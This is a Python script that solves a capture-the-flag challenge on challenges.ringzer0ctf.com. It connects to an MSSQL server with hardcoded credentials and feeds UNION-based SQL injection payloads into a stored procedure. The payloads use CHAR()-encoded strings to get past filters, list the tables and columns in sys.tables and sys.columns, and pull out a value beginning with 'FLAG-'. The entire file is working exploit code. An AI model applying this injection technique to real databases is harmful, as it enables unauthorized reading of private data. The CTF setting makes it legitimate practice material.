#!/usr/bin/env python3
import os
import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10360
USER = "worker"
PASSWORD = "NorthSec2023!"
DB = "god"


def call(cur, tail):
    payload = "' UNION SELECT 0," + tail + "--"
    print("\nLEN", len(payload), "PAYLOAD", payload)
    try:
        cur.execute("EXEC dbo.UnionSQLi @username=%s,@password=%s", (payload, "x"))
        out = []
        while True:
            if cur.description:
                out.extend(tuple(r) for r in cur.fetchall())
            if not cur.nextset():
                break
        for r in out:
            print("ROW:", r)
        return out
    except Exception as e:
        print("ERR:", repr(e))
        return []


def main():
    print("NONCE:", os.environ.get("VERIFY_NONCE", ""))
    con = pymssql.connect(server=HOST, port=PORT, user=USER, password=PASSWORD, database=DB, login_timeout=8, timeout=20)
    cur = con.cursor()
    tables = []
    probes = [
        "name,name FROM sys.tables",
        "name COLLATE DATABASE_DEFAULT,name COLLATE DATABASE_DEFAULT FROM sys.tables",
        "name,name FROM sys.tables WHERE name>CHAR(65)",
        "name,name FROM sys.tables WHERE name<>CHAR(65)+CHAR(99)+CHAR(99)+CHAR(111)+CHAR(117)+CHAR(110)+CHAR(116)+CHAR(115)",
    ]
    for p in probes:
        for r in call(cur, p):
            if len(r) == 3 and r[0] != "ERROR":
                for v in r[1:]:
                    if isinstance(v, str):
                        tables.append(v)
    tables = sorted(set(tables))
    print("TABLES:", tables)
    for t in tables:
        if t == "Accounts":
            continue
        expr = "+".join("CHAR(%d)" % ord(ch) for ch in t)
        for r in call(cur, "c.name,c.name FROM sys.columns c,sys.tables t WHERE c.object_id=t.object_id AND t.name="+expr):
            pass
        # Use likely column names if metadata did not work.
        for col in ["flag", "FLAG", "value", "secret"]:
            tail = f"{col},{col} FROM {t}"
            if len("' UNION SELECT 0," + tail + "--") <= 150:
                rows = call(cur, tail)
                for row in rows:
                    for v in row:
                        if isinstance(v, str) and v.startswith("FLAG-"):
                            print("FLAG:", v)
                            return


if __name__ == "__main__":
    main()
